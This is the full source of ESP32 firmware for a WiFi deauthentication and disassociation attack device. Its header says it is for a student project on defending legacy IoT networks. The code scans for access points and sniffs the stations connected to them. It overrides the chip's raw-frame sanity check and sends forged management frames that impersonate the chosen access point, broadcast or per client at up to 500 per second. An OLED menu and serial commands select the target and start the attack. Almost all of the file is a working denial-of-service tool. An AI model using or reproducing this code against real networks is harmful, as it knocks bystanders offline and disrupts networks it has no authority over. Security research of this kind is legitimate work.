/*
 * ESP32 Layer-2 DoS / Deauthentication + Disassociation Attack Node
 * FYP: Defending Legacy IoT Networks Against Layer-2 Wireless DoS
 * Firmware v1.1 + 0.91" (128x32) OLED + 4-Button Menu
 * Pins: OLED SDA=21 SCL=22 | Buttons to GND: SEL=25 BACK=26 UP=27 DOWN=32
 */

#include <Arduino.h>

/*
 * Types and constants sit above the remaining includes on purpose. The builder
 * injects generated prototypes after the last #include, so anything declared
 * before that point is visible to them. Do not move this block below.
 */

#define FW_VERSION "1.1"

#define SCREEN_WIDTH    128
#define SCREEN_HEIGHT   32
#define OLED_RESET      -1
#define SCREEN_ADDRESS  0x3C
#define SDA_PIN         21
#define SCL_PIN         22

#define BTN_SEL         25
#define BTN_BACK        26
#define BTN_UP          27
#define BTN_DOWN        32

#define SUBTYPE_DEAUTH    0xC0
#define SUBTYPE_DISASSOC  0xA0

#define FRAME_DEAUTH      0x01
#define FRAME_DISASSOC    0x02
#define FRAME_BOTH        0x03

#define LED_PIN 2
#define MAX_APS 40
#define MAX_CLIENTS 32
#define PPS_MAX 500
#define CH_LOCK_TRIES 5
#define MENU_PPS 100

typedef struct {
  uint8_t frame_ctrl[2];
  uint8_t duration[2];
  uint8_t dest[6];
  uint8_t src[6];
  uint8_t bssid[6];
  uint8_t seq_ctrl[2];
  uint8_t reason[2];
} __attribute__((packed)) mgmt_frame_t;

struct ap_entry_t { uint8_t bssid[6]; char ssid[33]; uint8_t ch; int rssi; };

struct client_entry_t { uint8_t mac[6]; uint8_t ap[6]; uint8_t ch; };

struct target_t { uint8_t bssid[6]; uint8_t client[6]; bool unicast; char ssid[33]; uint8_t ch; int rssi; };

#include <Wire.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_err.h>
#include <string.h>

extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) { return 0; }

Adafruit_SSD1306 oled(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, OLED_RESET);
bool oledReady = false;
uint32_t lastOledMs = 0;

mgmt_frame_t frame;
static const uint8_t BROADCAST[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

const char* AP_SSID = "ESP32-Deauther";
const char* AP_PASS = "esp32wroom32";

ap_entry_t aps[MAX_APS];
int        apCount = 0;

client_entry_t clients[MAX_CLIENTS];
volatile int   clientCount = 0;

bool     attacking   = false;
bool     unicast     = false;
uint8_t  targetBssid[6];
uint8_t  targetClient[6];
char     targetSsid[33] = "";
uint8_t  targetCh    = 1;
int      targetRssi  = 0;
int      selectedIdx = -1;
uint8_t  frameMode   = FRAME_DEAUTH;
uint16_t reasonCode  = 2;
uint16_t seq         = 0;
uint32_t periodUs    = 50000;
uint32_t lastSendUs  = 0;
uint32_t burstLimit  = 0;
uint32_t sent        = 0;
uint32_t failed      = 0;
uint32_t totalSent   = 0;
uint32_t startedAt   = 0;
uint32_t lastTxErrMs = 0;

uint8_t  sniffBssid[6];

enum { BTN_NONE = -1, B_SEL = 0, B_BACK = 1, B_UP = 2, B_DOWN = 3 };
const int btnPins[4] = {BTN_SEL, BTN_BACK, BTN_UP, BTN_DOWN};

int  menuPage     = 0;
int  menuCursor   = 0;
bool scanDetailOn = false;

// ===== FORWARD DECLARATIONS: load-bearing, do not delete =====
void oledInit();
void oledShowLines(const char*, const char* = "", const char* = "", const char* = "");
const char* modeName(uint8_t);
void oledUpdateAttackLive();
void initButtons();
int  readButton();
void printHelp();
void printMac(const uint8_t*);
bool parseMac(const char*, uint8_t*);
void lookupSsid(const uint8_t*, char*);
void fillAp(target_t*, const ap_entry_t*);
void addClient(const uint8_t*);
void doClients(target_t*, uint32_t);
bool lockChannel();
void doScan();
void sendFrame();
bool resolveTarget(const String&, target_t*);
void beginAttack(target_t*, uint32_t, uint16_t, uint32_t);
void stopAttack();
void cmdAttack(const String&, uint8_t);
void drawMenu();
void handleMenuButton(int);

// ---------------------------------------------------------------------------
// OLED helpers (4 rows x 21 chars at text size 1)
// ---------------------------------------------------------------------------
void oledInit() {
  Wire.begin(SDA_PIN, SCL_PIN);
  oledReady = oled.begin(SSD1306_SWITCHCAPVCC, SCREEN_ADDRESS);
  if (oledReady) {
    oled.clearDisplay();
    oled.setTextColor(SSD1306_WHITE);
    oled.setTextSize(1);
    oled.display();
  }
}

void oledShowLines(const char* l0, const char* l1, const char* l2, const char* l3) {
  if (!oledReady) return;
  const char* lines[4] = {l0, l1, l2, l3};
  oled.clearDisplay();
  oled.setTextColor(SSD1306_WHITE);
  oled.setTextSize(1);
  for (int r = 0; r < 4; r++) {
    char buf[22];
    strncpy(buf, lines[r] ? lines[r] : "", 21);
    buf[21] = '\0';
    oled.setCursor(0, r * 8);
    oled.print(buf);
  }
  oled.display();
}

const char* modeName(uint8_t m) {
  if (m == FRAME_DEAUTH)   return "deauth";
  if (m == FRAME_DISASSOC) return "disassoc";
  return "both";
}

void oledUpdateAttackLive() {
  if (!oledReady || !attacking) return;
  char line1[22], line2[22], line3[22];
  snprintf(line1, sizeof(line1), "TGT: %.16s", targetSsid[0] ? targetSsid : "MAC");
  snprintf(line2, sizeof(line2), "%s CH:%u R:%u", modeName(frameMode), targetCh, reasonCode);
  snprintf(line3, sizeof(line3), "S:%lu F:%lu", (unsigned long)sent, (unsigned long)failed);
  oledShowLines("ATTACK [ON]", line1, line2, line3);
}

// ---------------------------------------------------------------------------
// Buttons
// ---------------------------------------------------------------------------
void initButtons() {
  for (int i = 0; i < 4; i++) {
    if (btnPins[i] >= 0) pinMode(btnPins[i], INPUT_PULLUP);
  }
}

int readButton() {
  for (int i = 0; i < 4; i++) {
    if (btnPins[i] >= 0 && digitalRead(btnPins[i]) == LOW) {
      delay(120);
      while (digitalRead(btnPins[i]) == LOW) { delay(10); }
      return i;
    }
  }
  return BTN_NONE;
}

// ---------------------------------------------------------------------------
void printHelp() {
  Serial.println();
  Serial.println("Commands:");
  Serial.println("  scan                              scan + freeze AP list");
  Serial.println("  clients <idx|BSSID> [secs]        sniff stations, default 10 s");
  Serial.println("  frame <deauth|disassoc|both>      frame type for attacks");
  Serial.println("  attack <idx|BSSID|clientMAC> [pps] [reason] [count]");
  Serial.println("  deauth <target> [pps] [reason] [count]");
  Serial.println("  disassoc <target> [pps] [reason] [count]");
  Serial.println("  stop | status | help");
  Serial.println();
  Serial.printf("defaults: 20 pps, max %u pps, reason 2/8, count 0 = unlimited\n\n", PPS_MAX);
}

void printMac(const uint8_t* m) {
  Serial.printf("%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
}

bool parseMac(const char* s, uint8_t* out) {
  unsigned v[6];
  if (sscanf(s, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) return false;
  for (int i = 0; i < 6; i++) {
    if (v[i] > 0xFF) return false;
    out[i] = (uint8_t)v[i];
  }
  return true;
}

void lookupSsid(const uint8_t* bssid, char* out) {
  strcpy(out, "?");
  for (int i = 0; i < apCount; i++) {
    if (memcmp(aps[i].bssid, bssid, 6) == 0) {
      strncpy(out, aps[i].ssid, 32);
      out[32] = 0;
      return;
    }
  }
}

// Zeroes the whole struct first: callers build this on the stack.
void fillAp(target_t* t, const ap_entry_t* a) {
  memset(t, 0, sizeof(*t));
  memcpy(t->bssid, a->bssid, 6);
  t->unicast = false;
  strncpy(t->ssid, a->ssid, 32);
  t->ssid[32] = 0;
  t->ch   = a->ch;
  t->rssi = a->rssi;
}

// ---------------------------------------------------------------------------
// Station harvesting
// ---------------------------------------------------------------------------
void addClient(const uint8_t* mac) {
  int n = clientCount;
  for (int i = 0; i < n; i++) if (memcmp(clients[i].mac, mac, 6) == 0) return;
  if (n >= MAX_CLIENTS) return;
  memcpy(clients[n].mac, mac, 6);
  memcpy(clients[n].ap, sniffBssid, 6);
  clients[n].ch = targetCh;
  clientCount = n + 1;
}

void IRAM_ATTR snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  const uint8_t* d = p->payload;
  if (p->rx_ctrl.sig_len < 24) return;

  const uint8_t* a1 = d + 4;
  const uint8_t* a2 = d + 10;
  const uint8_t* sta = NULL;

  if (memcmp(a1, sniffBssid, 6) == 0)      sta = a2;
  else if (memcmp(a2, sniffBssid, 6) == 0) sta = a1;
  else return;

  if (sta[0] & 0x01) return;
  if (memcmp(sta, sniffBssid, 6) == 0) return;
  addClient(sta);
}

void doClients(target_t* t, uint32_t secs) {
  if (secs == 0) secs = 10;
  if (secs > 120) secs = 120;

  memcpy(sniffBssid, t->bssid, 6);
  targetCh = t->ch;
  clientCount = 0;

  char l1[22], l2[22];
  snprintf(l1, sizeof(l1), "AP: %.17s", t->ssid);
  snprintf(l2, sizeof(l2), "CH:%u  %lus", t->ch, (unsigned long)secs);
  oledShowLines("SNIFF CLIENTS", l1, l2, "Listening...");

  Serial.print("Sniffing stations on '"); Serial.print(t->ssid);
  Serial.print("' ch "); Serial.print(t->ch);
  Serial.printf(" for %us ...\n", secs);

  if (!lockChannel()) return;

  wifi_promiscuous_filter_t filt;
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_promiscuous(true);

  uint32_t end = millis() + secs * 1000;
  while ((int32_t)(millis() - end) < 0) {
    delay(50);
    if (oledReady && (millis() - lastOledMs >= 250)) {
      lastOledMs = millis();
      char cntLine[22];
      snprintf(cntLine, sizeof(cntLine), "Found: %d sta", (int)clientCount);
      oledShowLines("SNIFF CLIENTS", l1, l2, cntLine);
    }
  }

  esp_wifi_set_promiscuous(false);

  int n = clientCount;
  if (n == 0) {
    Serial.println("no stations seen (idle AP, wrong channel, or 5 GHz)");
    oledShowLines("SNIFF CLIENTS", l1, "No stations seen", "");
    return;
  }
  char foundMsg[22];
  snprintf(foundMsg, sizeof(foundMsg), "%d station(s) frozen", n);
  oledShowLines("SNIFF CLIENTS", l1, foundMsg, "Use MAC w/ attack");

  Serial.printf("%d station(s) - list frozen, use MAC with attack\n", n);
  for (int i = 0; i < n; i++) {
    Serial.printf("  [%d] ", i); printMac(clients[i].mac); Serial.println();
  }
}

// ---------------------------------------------------------------------------
bool lockChannel() {
  for (int i = 0; i < CH_LOCK_TRIES; i++) {
    esp_wifi_set_channel(targetCh, WIFI_SECOND_CHAN_NONE);
    delay(10);
    uint8_t now; wifi_second_chan_t sec;
    esp_wifi_get_channel(&now, &sec);
    if (now == targetCh) { Serial.printf("  radio locked on ch %u\n", now); return true; }
  }
  Serial.printf("  WARNING: radio stuck, wanted ch %u - aborting\n", targetCh);
  return false;
}

// ---------------------------------------------------------------------------
void doScan() {
  apCount = 0;
  clientCount = 0;
  selectedIdx = -1;

  oledShowLines("WIFI SCAN", "Scanning 2.4GHz...", "", "");

  int n = WiFi.scanNetworks(false, true);
  if (n <= 0) {
    Serial.println("scan failed / no networks");
    oledShowLines("WIFI SCAN", "No networks found", "", "");
    return;
  }

  Serial.printf("%-4s %-26s %-18s %-4s %s\n", "IDX", "SSID", "BSSID", "CH", "RSSI");
  for (int i = 0; i < n && apCount < MAX_APS; i++) {
    ap_entry_t& a = aps[apCount];
    memcpy(a.bssid, WiFi.BSSID(i), 6);
    strncpy(a.ssid, WiFi.SSID(i).c_str(), sizeof(a.ssid) - 1);
    a.ssid[sizeof(a.ssid) - 1] = 0;
    a.ch   = WiFi.channel(i);
    a.rssi = WiFi.RSSI(i);

    Serial.printf("%-4d %-26s %-18s %-4u %d\n",
      apCount, a.ssid, WiFi.BSSIDstr(i).c_str(), a.ch, a.rssi);
    apCount++;
  }
  char l1[22], l2[22];
  snprintf(l1, sizeof(l1), "Found: %d APs", apCount);
  snprintf(l2, sizeof(l2), "[0] %.15s", aps[0].ssid[0] ? aps[0].ssid : "<hidden>");
  oledShowLines("SCAN COMPLETE", l1, l2, "List frozen");

  Serial.printf("%d networks - list frozen, indices valid until next scan\n", apCount);
}

// ---------------------------------------------------------------------------
void sendFrame() {
  if (unicast) memcpy(frame.dest, targetClient, 6);
  else         memcpy(frame.dest, BROADCAST, 6);

  memcpy(frame.src,   targetBssid, 6);
  memcpy(frame.bssid, targetBssid, 6);

  if (frameMode == FRAME_BOTH)
    frame.frame_ctrl[0] = (sent & 1) ? SUBTYPE_DISASSOC : SUBTYPE_DEAUTH;
  else
    frame.frame_ctrl[0] = (frameMode == FRAME_DISASSOC) ? SUBTYPE_DISASSOC : SUBTYPE_DEAUTH;

  frame.seq_ctrl[0] = (uint8_t)((seq << 4) & 0xF0);
  frame.seq_ctrl[1] = (uint8_t)(seq >> 4);
  seq = (seq + 1) & 0x0FFF;

  frame.reason[0] = reasonCode & 0xFF;
  frame.reason[1] = (reasonCode >> 8) & 0xFF;

  esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, &frame, sizeof(frame), false);
  if (err == ESP_OK) {
    sent++;
    totalSent++;
  } else {
    failed++;
    uint32_t nowMs = millis();
    if (failed == 1 || (uint32_t)(nowMs - lastTxErrMs) >= 1000) {
      lastTxErrMs = nowMs;
      Serial.printf("[TX ERR] esp_wifi_80211_tx failed: %s (0x%X) [F=%lu]\n",
                    esp_err_to_name(err), (unsigned)err, (unsigned long)failed);
    }
  }
}

bool resolveTarget(const String& arg, target_t* t) {
  memset(t, 0, sizeof(*t));

  if (arg.indexOf(':') >= 0) {
    uint8_t mac[6];
    if (!parseMac(arg.c_str(), mac)) { Serial.println("malformed MAC"); return false; }

    for (int i = 0; i < clientCount; i++) {
      if (memcmp(clients[i].mac, mac, 6) == 0) {
        memcpy(t->bssid, clients[i].ap, 6);
        memcpy(t->client, mac, 6);
        t->unicast = true;
        t->ch = clients[i].ch;
        lookupSsid(t->bssid, t->ssid);
        Serial.print("Unicast to station "); printMac(mac);
        Serial.print(" via '"); Serial.print(t->ssid); Serial.println("'");
        return true;
      }
    }

    for (int i = 0; i < apCount; i++) {
      if (memcmp(aps[i].bssid, mac, 6) == 0) { fillAp(t, &aps[i]); return true; }
    }

    Serial.print("Locating "); printMac(mac); Serial.println(" ...");
    int n = WiFi.scanNetworks(false, true);
    for (int i = 0; i < n; i++) {
      if (memcmp(WiFi.BSSID(i), mac, 6) == 0) {
        ap_entry_t tmp;
        memcpy(tmp.bssid, mac, 6);
        strncpy(tmp.ssid, WiFi.SSID(i).c_str(), 32);
        tmp.ssid[32] = 0;
        tmp.ch   = WiFi.channel(i);
        tmp.rssi = WiFi.RSSI(i);
        fillAp(t, &tmp);
        return true;
      }
    }
    Serial.println("MAC not found (out of range, 5 GHz, or not associated)");
    return false;
  }

  if (apCount == 0) { Serial.println("list empty - run 'scan' first"); return false; }
  int idx = arg.toInt();
  if (idx < 0 || idx >= apCount) { Serial.printf("bad index (0-%d)\n", apCount - 1); return false; }
  fillAp(t, &aps[idx]);
  return true;
}

void beginAttack(target_t* t, uint32_t pps, uint16_t reason, uint32_t count) {
  if (attacking) stopAttack();

  memcpy(targetBssid, t->bssid, 6);
  memset(targetClient, 0, 6);
  if (t->unicast) memcpy(targetClient, t->client, 6);
  unicast = t->unicast;
  strncpy(targetSsid, t->ssid, 32);
  targetSsid[32] = 0;
  targetCh   = t->ch;
  targetRssi = t->rssi;
  reasonCode = reason;
  burstLimit = count;

  Serial.print("Target: '"); Serial.print(targetSsid);
  Serial.print("'  BSSID "); printMac(targetBssid);
  Serial.printf("  ch %u  rssi %d  %s  pps %u  reason %u  count %u\n",
    targetCh, t->rssi, unicast ? "unicast" : "broadcast", pps, reason, count);

  if (!lockChannel()) { attacking = false; return; }

  periodUs    = 1000000UL / pps;
  sent = failed = 0;
  lastTxErrMs = 0;
  startedAt   = millis();
  lastSendUs  = micros() - periodUs;
  attacking   = true;
  lastOledMs  = 0;
  oledUpdateAttackLive();
  Serial.printf("Attacking with %s at ~%u pps. 'stop' to halt.\n", modeName(frameMode), pps);
}

void stopAttack() {
  if (!attacking) {
    Serial.println("not attacking");
    return;
  }

  attacking = false;
  uint32_t ms = millis() - startedAt;
  if (ms == 0) ms = 1;

  char l1[22], l2[22], l3[22];
  snprintf(l1, sizeof(l1), "Sent: %lu", (unsigned long)sent);
  snprintf(l2, sizeof(l2), "Fail: %lu  %lums", (unsigned long)failed, (unsigned long)ms);
  snprintf(l3, sizeof(l3), "Total: %lu", (unsigned long)totalSent);
  oledShowLines("ATTACK STOPPED", l1, l2, l3);

  Serial.printf("Stopped after %lums: %u sent, %u failed\n", ms, sent, failed);
  Serial.printf("effective rate ~%u pps, lifetime total %u\n", sent * 1000 / ms, totalSent);
  burstLimit = 0;
}

void cmdAttack(const String& args, uint8_t forcedMode) {
  String rest = args;
  rest.trim();
  if (rest.length() == 0) {
    Serial.println("usage: attack <idx|BSSID|clientMAC> [pps] [reason] [count]");
    return;
  }

  String tok[4];
  int nt = 0, start = 0;
  while (nt < 4 && start <= (int)rest.length()) {
    int sp = rest.indexOf(' ', start);
    if (sp < 0) sp = rest.length();
    tok[nt++] = rest.substring(start, sp);
    start = sp + 1;
  }

  uint32_t pps    = (nt > 1) ? tok[1].toInt() : 20;
  uint16_t reason = (nt > 2) ? (uint16_t)tok[2].toInt() : 0;
  uint32_t count  = (nt > 3) ? tok[3].toInt() : 0;

  if (forcedMode) frameMode = forcedMode;
  if (pps == 0) pps = 20;
  if (pps > PPS_MAX) pps = PPS_MAX;
  if (reason == 0) reason = (frameMode == FRAME_DISASSOC) ? 8 : 2;

  target_t t;
  if (!resolveTarget(tok[0], &t)) return;
  beginAttack(&t, pps, reason, count);
  drawMenu();
}

// ---------------------------------------------------------------------------
// Menu renderer
// ---------------------------------------------------------------------------
void drawMenu() {
  if (!oledReady) return;

  if (menuPage == 0) {
    const char* items[4] = {"1. Scan", "2. Select", "3. Attack", "4. Info"};
    int start = (menuCursor > 1) ? 1 : 0;
    char r1[22], r2[22], r3[22];
    snprintf(r1, sizeof(r1), "%c%s", (start == menuCursor) ? '*' : ' ', items[start]);
    snprintf(r2, sizeof(r2), "%c%s", (start + 1 == menuCursor) ? '*' : ' ', items[start + 1]);
    snprintf(r3, sizeof(r3), "%c%s", (start + 2 == menuCursor) ? '*' : ' ', items[start + 2]);
    oledShowLines("FYP L2 NODE", r1, r2, r3);
  }
  else if (menuPage == 1) {
    if (apCount <= 0) {
      oledShowLines("SCAN (0)", "No APs cached", "SEL: Rescan", "BACK: Menu");
      return;
    }
    if (scanDetailOn) {
      int idx = (menuCursor > 0 && menuCursor <= apCount) ? (menuCursor - 1) : 0;
      char l1[22], l2[22], l3[22];
      snprintf(l1, sizeof(l1), "%.21s", aps[idx].ssid[0] ? aps[idx].ssid : "<hidden>");
      snprintf(l2, sizeof(l2), "%02X:%02X:%02X:%02X:%02X:%02X",
               aps[idx].bssid[0], aps[idx].bssid[1], aps[idx].bssid[2],
               aps[idx].bssid[3], aps[idx].bssid[4], aps[idx].bssid[5]);
      snprintf(l3, sizeof(l3), "CH:%u RSSI:%d", aps[idx].ch, aps[idx].rssi);
      oledShowLines("AP INFO", l1, l2, l3);
      return;
    }
    char hdr[22], r1[22], r2[22];
    snprintf(hdr, sizeof(hdr), "SCAN (%d APs)", apCount);
    snprintf(r1, sizeof(r1), "%cRESCAN", (menuCursor == 0) ? '*' : ' ');
    if (menuCursor == 0) {
      snprintf(r2, sizeof(r2), " [0] %.16s", aps[0].ssid[0] ? aps[0].ssid : "<hidden>");
    } else {
      int i = menuCursor - 1;
      snprintf(r2, sizeof(r2), "*[%d] %.15s", i, aps[i].ssid[0] ? aps[i].ssid : "<hidden>");
    }
    oledShowLines(hdr, r1, r2, "SEL:Go BACK:Menu");
  }
  else if (menuPage == 2) {
    if (apCount <= 0) {
      oledShowLines("SELECT TARGET", "Scan first!", "", "BACK: Menu");
      return;
    }
    if (menuCursor >= apCount) menuCursor = 0;
    char l1[22], l2[22], l3[22];
    snprintf(l1, sizeof(l1), "*[%d] %.16s", menuCursor, aps[menuCursor].ssid[0] ? aps[menuCursor].ssid : "<hidden>");
    snprintf(l2, sizeof(l2), "CH:%u RSSI:%d", aps[menuCursor].ch, aps[menuCursor].rssi);
    snprintf(l3, sizeof(l3), "SEL:Pick BACK:Menu");
    oledShowLines("SELECT TARGET", l1, l2, l3);
  }
  else if (menuPage == 3) {
    if (attacking) {
      oledUpdateAttackLive();
      return;
    }
    if (selectedIdx < 0 || selectedIdx >= apCount) {
      oledShowLines("ATTACK [OFF]", "No AP selected", "Use 2. Select", "BACK: Menu");
      return;
    }
    char l1[22], l2[22], l3[22];
    snprintf(l1, sizeof(l1), "TGT: %.16s", targetSsid[0] ? targetSsid : "MAC");
    snprintf(l2, sizeof(l2), "Mode:%s CH:%u", modeName(frameMode), targetCh);
    snprintf(l3, sizeof(l3), "SEL:Start BACK:Out");
    oledShowLines("ATTACK [OFF]", l1, l2, l3);
  }
  else if (menuPage == 4) {
    char l1[22], l2[22], l3[22];
    snprintf(l1, sizeof(l1), "FW v%s  APs:%d", FW_VERSION, apCount);
    snprintf(l2, sizeof(l2), "Atk:%s Mode:%s", attacking ? "ON" : "OFF", modeName(frameMode));
    snprintf(l3, sizeof(l3), "Total TX: %lu", (unsigned long)totalSent);
    oledShowLines("NODE INFO", l1, l2, l3);
  }
}

void handleMenuButton(int btn) {
  if (btn == BTN_NONE) return;

  if (menuPage == 0) {
    if (btn == B_UP)        { menuCursor = (menuCursor == 0) ? 3 : menuCursor - 1; drawMenu(); }
    else if (btn == B_DOWN) { menuCursor = (menuCursor + 1) % 4; drawMenu(); }
    else if (btn == B_SEL) {
      int choice = menuCursor;
      menuCursor = 0;
      scanDetailOn = false;
      if (choice == 0) {
        doScan();
        menuPage = 1;
      } else if (choice == 1) {
        menuPage = 2;
      } else if (choice == 2) {
        menuPage = 3;
      } else {
        menuPage = 4;
      }
      drawMenu();
    }
    return;
  }

  if (menuPage == 1) {
    if (scanDetailOn) { scanDetailOn = false; drawMenu(); return; }
    if (btn == B_BACK) { menuPage = 0; menuCursor = 0; drawMenu(); return; }
    int maxC = apCount;
    if (btn == B_UP)        { menuCursor = (maxC <= 0) ? 0 : ((menuCursor == 0) ? maxC : menuCursor - 1); drawMenu(); }
    else if (btn == B_DOWN) { menuCursor = (maxC <= 0) ? 0 : ((menuCursor >= maxC) ? 0 : menuCursor + 1); drawMenu(); }
    else if (btn == B_SEL) {
      if (menuCursor == 0 || apCount <= 0) {
        doScan();
        menuCursor = 0;
      } else {
        scanDetailOn = true;
      }
      drawMenu();
    }
    return;
  }

  if (menuPage == 2) {
    if (btn == B_BACK) { menuPage = 0; menuCursor = 0; drawMenu(); return; }
    if (apCount <= 0) return;
    if (btn == B_UP)        { menuCursor = (menuCursor == 0) ? apCount - 1 : menuCursor - 1; drawMenu(); }
    else if (btn == B_DOWN) { menuCursor = (menuCursor + 1) % apCount; drawMenu(); }
    else if (btn == B_SEL) {
      selectedIdx = menuCursor;
      target_t t;
      fillAp(&t, &aps[selectedIdx]);
      memcpy(targetBssid, t.bssid, 6);
      memset(targetClient, 0, 6);
      unicast = false;
      strncpy(targetSsid, t.ssid, 32);
      targetSsid[32] = 0;
      targetCh = t.ch;
      targetRssi = t.rssi;
      menuPage = 3;
      menuCursor = 0;
      drawMenu();
    }
    return;
  }

  if (menuPage == 3) {
    if (btn == B_BACK) {
      if (attacking) stopAttack();
      menuPage = 0;
      menuCursor = 0;
      drawMenu();
      return;
    }
    if (btn == B_SEL) {
      if (attacking) {
        stopAttack();
      } else if (selectedIdx >= 0 && selectedIdx < apCount) {
        target_t t;
        fillAp(&t, &aps[selectedIdx]);
        uint16_t rsn = (frameMode == FRAME_DISASSOC) ? 8 : 2;
        beginAttack(&t, MENU_PPS, rsn, 0);
      }
      drawMenu();
      return;
    }
    if (!attacking && (btn == B_UP || btn == B_DOWN)) {
      if (frameMode == FRAME_DEAUTH)        frameMode = FRAME_DISASSOC;
      else if (frameMode == FRAME_DISASSOC) frameMode = FRAME_BOTH;
      else                                  frameMode = FRAME_DEAUTH;
      drawMenu();
    }
    return;
  }

  if (menuPage == 4) {
    if (btn == B_SEL || btn == B_BACK) {
      menuPage = 0;
      menuCursor = 0;
      drawMenu();
    }
  }
}

// ---------------------------------------------------------------------------
void setup() {
  Serial.begin(115200);
  Serial.setTimeout(50);
  delay(500);

  initButtons();
  oledInit();
  oledShowLines("FYP L2 DoS Node", "FW v" FW_VERSION, "OLED 0.91 128x32", "Init WiFi...");

  memset(&frame, 0, sizeof(frame));
  frame.duration[0] = 0x00; frame.duration[1] = 0x00;

  if (LED_PIN >= 0) { pinMode(LED_PIN, OUTPUT); digitalWrite(LED_PIN, LOW); }

  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS, 1);
  WiFi.setSleep(false);

  oledShowLines("FYP L2 DoS Node", "FW v" FW_VERSION, "Menu + Serial OK", oledReady ? "OLED: OK" : "OLED: N/A");
  delay(800);
  drawMenu();

  Serial.printf("\nESP32 attack node v%s ready. frame len = %u bytes\n",
    FW_VERSION, (unsigned)sizeof(frame));
  printHelp();
}

void loop() {
  handleMenuButton(readButton());

  if (Serial.available()) {
    String cmd = Serial.readStringUntil('\n');
    cmd.trim();

    if (cmd == "scan") { doScan(); if (attacking) lockChannel(); drawMenu(); }
    else if (cmd == "stop") { stopAttack(); drawMenu(); }
    else if (cmd == "help") { printHelp(); }
    else if (cmd == "status") {
      Serial.printf("attacking=%s  frame=%s  target='%s'  %s  ch=%u  period=%luus  sent=%u  failed=%u  total=%u\n",
        attacking ? "yes" : "no", modeName(frameMode), targetSsid,
        unicast ? "unicast" : "broadcast", targetCh, (unsigned long)periodUs, sent, failed, totalSent);
      char l1[22], l2[22], l3[22];
      snprintf(l1, sizeof(l1), "State: %s", attacking ? "ACTIVE" : "IDLE");
      snprintf(l2, sizeof(l2), "Mode: %.14s", modeName(frameMode));
      snprintf(l3, sizeof(l3), "CH:%u Sent:%lu", targetCh, (unsigned long)totalSent);
      oledShowLines("STATUS", l1, l2, l3);
    }
    else if (cmd.startsWith("frame ")) {
      String m = cmd.substring(6); m.trim();
      if (m == "deauth")        { frameMode = FRAME_DEAUTH;   Serial.println("frame = deauth"); oledShowLines("FRAME MODE", "Set: deauth", "", ""); }
      else if (m == "disassoc") { frameMode = FRAME_DISASSOC; Serial.println("frame = disassoc"); oledShowLines("FRAME MODE", "Set: disassoc", "", ""); }
      else if (m == "both")     { frameMode = FRAME_BOTH;     Serial.println("frame = deauth+disassoc"); oledShowLines("FRAME MODE", "Set: deauth+disassoc", "", ""); }
      else Serial.println("usage: frame <deauth|disassoc|both>");
    }
    else if (cmd.startsWith("clients")) {
      String a = cmd.substring(7); a.trim();
      uint32_t secs = 10;
      int sp = a.indexOf(' ');
      if (sp > 0) { secs = a.substring(sp + 1).toInt(); a = a.substring(0, sp); }
      target_t t;
      if (a.length() && resolveTarget(a, &t)) doClients(&t, secs);
      else if (!a.length()) Serial.println("usage: clients <idx|BSSID> [secs]");
      drawMenu();
    }
    else if (cmd.startsWith("attack"))   { cmdAttack(cmd.substring(6), 0); }
    else if (cmd.startsWith("deauth"))   { cmdAttack(cmd.substring(6), FRAME_DEAUTH); }
    else if (cmd.startsWith("disassoc")) { cmdAttack(cmd.substring(9), FRAME_DISASSOC); }
    else Serial.println("unknown command (try 'help')");
  }

  if (attacking) {
    if (burstLimit && (sent + failed) >= burstLimit) {
      stopAttack();
      drawMenu();
    } else {
      uint32_t now = micros();
      if ((uint32_t)(now - lastSendUs) >= periodUs) {
        lastSendUs = now;
        sendFrame();
      }
      if (oledReady && (millis() - lastOledMs >= 250)) {
        lastOledMs = millis();
        oledUpdateAttackLive();
      }
    }
  }

  if (LED_PIN >= 0) digitalWrite(LED_PIN, attacking ? HIGH : LOW);
}
